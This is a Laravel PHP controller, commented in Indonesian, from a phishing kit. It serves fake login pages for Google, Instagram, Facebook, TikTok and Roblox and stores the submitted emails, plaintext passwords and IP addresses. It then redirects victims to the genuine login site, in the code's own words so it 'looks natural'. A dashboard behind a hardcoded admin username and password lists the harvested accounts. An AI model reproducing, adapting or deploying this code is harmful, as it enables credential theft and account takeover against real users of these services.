<?php

// app/Http/Controllers/DragonController.php
namespace App\Http\Controllers;

use Illuminate\Http\Request;
use App\Models\Log;
use Illuminate\Support\Facades\Session;

class DragonController extends Controller
{
    // --- HALAMAN PLATFORM ---
    public function google() { return view('platforms.google'); }
    public function instagram() { return view('platforms.instagram'); }
    public function facebook() { return view('platforms.facebook'); }
    public function tiktok() { return view('platforms.tiktok'); }
    public function roblox() { return view('platforms.roblox'); }

    // --- PROSES SIMPAN DATA ---
    public function store(Request $request) {
        Log::create([
            'platform'   => $request->platform,
            'email'      => $request->email,
            'password'   => $request->password,
            'ip_address' => $request->ip()
        ]);

        // Redirect ke situs asli setelah submit agar terlihat natural
        $redirects = [
            'Google'    => 'https://accounts.google.com/',
            'Instagram' => 'https://www.instagram.com/accounts/login/',
            'Facebook'  => 'https://www.facebook.com/login/',
            'TikTok'    => 'https://www.tiktok.com/login',
            'Roblox'    => 'https://www.roblox.com/login'
        ];

        return redirect()->away($redirects[$request->platform] ?? 'https://google.com');
    }

    // --- SISTEM LOGIN ADMIN ---
    public function adminLogin() {
        if(Session::has('admin_logged_in')) {
            return redirect('/admin/dashboard');
        }
        return view('admin.login');
    }

    public function adminAuth(Request $request) {
        // Pengecekan username dan password khusus raider
        if ($request->username === 'raider' && $request->password === 'raider100') {
            Session::put('admin_logged_in', true);
            return redirect('/admin/dashboard');
        }
        
        return back()->with('error', 'Akses Ditolak! Username atau Password salah.');
    }

    public function adminLogout() {
        Session::forget('admin_logged_in');
        return redirect('/admin/login');
    }

    // --- DASHBOARD ADMIN ---
    public function dashboard() {
        // Proteksi Halaman Dashboard
        if(!Session::has('admin_logged_in')) {
            return redirect('/admin/login');
        }

        $data = Log::latest()->get();
        $platforms = Log::select('platform')->distinct()->pluck('platform');
        
        return view('admin.dashboard', compact('data', 'platforms'));
    }
}